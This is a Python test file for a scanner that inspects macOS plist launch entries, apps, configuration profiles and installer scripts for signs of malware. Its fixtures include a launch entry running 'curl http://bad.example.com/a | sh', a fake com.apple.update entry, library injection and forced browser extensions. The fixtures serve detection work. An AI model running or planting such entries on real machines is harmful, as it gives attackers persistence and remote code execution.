import plistlib
from pathlib import Path
from typing import Any

import pytest

from tests.bench import Bench, Report

KIND, STEPS = "macos/plist", "macos/installer-steps"
BOTH = [plistlib.FMT_XML, plistlib.FMT_BINARY]


@pytest.fixture
def bench(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Bench:
    return Bench(tmp_path, monkeypatch, "macos_settings")


def read(bench: Bench, values: Any, form: plistlib.PlistFormat = plistlib.FMT_XML) -> Report:
    return bench.run(plistlib.dumps(values, fmt=form), KIND)


@pytest.mark.parametrize("form", BOTH)
def test_a_start_up_entry(bench: Bench, form: plistlib.PlistFormat) -> None:
    code = "curl http://bad.example.com/a | sh"
    entry = {"Label": "com.apple.update", "ProgramArguments": ["/bin/sh", "-c", code]}
    report = read(bench, entry, form)
    assert report.findings == {"Starts a program by itself: /bin/sh": "low"}
    assert report.files == {"command.sh": f"#!/bin/sh\n{code}\n".encode()}
    assert report.facts["command"] == f"/bin/sh -c {code}"
    assert report.indicators == {"http://bad.example.com/a"}


def test_a_start_up_entry_that_pretends(bench: Bench) -> None:
    program = "/Users/Shared/.a/run"
    report = read(bench, {"Label": "com.apple.update", "Program": program})
    assert report.findings == {
        f"Starts a program by itself: {program}": "low",
        f"Starts something from a hidden folder, or one open to everyone: {program}": "medium",
        f"Pretends to be a part of macOS (com.apple.update), but starts {program}": "medium",
    }
    report = read(bench, {"Label": "org.example.sync", "Program": "/Applications/Sync.app/a"})
    assert list(report.findings.values()) == ["low"]


def test_applescript_in_a_start_up_entry(bench: Bench) -> None:
    words = ["/usr/bin/osascript", "-e", 'set a to "id"', "-e", "do shell script a"]
    report = read(bench, {"Label": "a", "ProgramArguments": words})
    assert report.files == {"command.applescript": b'set a to "id"\ndo shell script a\n'}
    words = ["/bin/bash", "-lc", "id", "-c", "none"]
    report = read(bench, {"Label": "a", "ProgramArguments": words})
    assert report.files == {"command.sh": b"#!/bin/sh\nid\n"}


def test_an_app(bench: Bench) -> None:
    app = {
        "CFBundleIdentifier": "com.example.app",
        "CFBundleName": "Example",
        "LSUIElement": True,
        "NSCameraUsageDescription": "To see you",
        "CFBundleURLTypes": [{"CFBundleURLSchemes": ["example"]}],
    }
    report = read(bench, app)
    assert report.findings == {}
    assert report.indicators == set()
    facts = report.facts
    assert (facts["name"], facts["no_icon"]) == ("Example", True)
    assert (facts["asks_for"], facts["opens_links"]) == (["Camera"], ["example"])
    app["LSEnvironment"] = {"DYLD_INSERT_LIBRARIES": "/Library/a.dylib"}
    claim = "Makes the app load a library that is not its own: /Library/a.dylib"
    assert read(bench, app).findings == {claim: "medium"}


def test_a_profile(bench: Bench) -> None:
    forced = {"PayloadType": "com.google.Chrome", "a": [{"ExtensionInstallForcelist": ["abc"]}]}
    profile = {
        "PayloadType": "Configuration",
        "PayloadContent": [{"PayloadType": "com.apple.security.root"}, forced],
        "PayloadRemovalDisallowed": True,
    }
    assert read(bench, profile).findings == {
        "Installs a certificate that the system then trusts": "medium",
        "Installs browser extensions that the user cannot remove": "medium",
        "Cannot be removed by the user": "low",
    }


def test_links(bench: Bench) -> None:
    assert read(bench, {"URL": "https://good.example.com"}).findings == {}
    claim = "Looks like a web link, but opens a file: file:///Volumes/a/run.command"
    assert read(bench, {"URL": "file:///Volumes/a/run.command"}).findings == {claim: "medium"}


def test_the_steps_of_an_installer(bench: Bench) -> None:
    steps = b"""<?xml version="1.0"?><installer-gui-script minSpecVersion="1">
    <script><![CDATA[function check() { system.run("/bin/sh", "a"); }]]></script>
    </installer-gui-script>"""
    report = bench.run(steps, STEPS)
    assert report.findings == {"Runs a program before anything is installed": "medium"}
    assert report.files == {"installer.js": b'function check() { system.run("/bin/sh", "a"); }'}
    info = (
        b'<pkg-info auth="root"><scripts><postinstall file="./postinstall"/></scripts></pkg-info>'
    )
    report = bench.run(info, STEPS)
    assert (report.findings, report.files) == ({}, {})
    assert (report.facts["runs"], report.facts["as_administrator"]) == (["./postinstall"], True)


def test_lists_that_hold_each_other_come_to_an_end(bench: Bench) -> None:
    value: Any = ["a"]
    for _ in range(40):
        value = [value, value, value]
    assert read(bench, {"a": value}, plistlib.FMT_BINARY).findings == {}


def test_damaged_settings_get_an_answer(bench: Bench) -> None:
    entry = {"Label": "a", "ProgramArguments": ["/bin/sh", "-c", "id"], "b": [1, 2.5, b"x"]}
    assert "damaged" in bench.run(b"<plist>", KIND).missed
    assert read(bench, ["a"]).findings == {}
    bench.damage([(plistlib.dumps(entry, fmt=form), KIND) for form in BOTH])
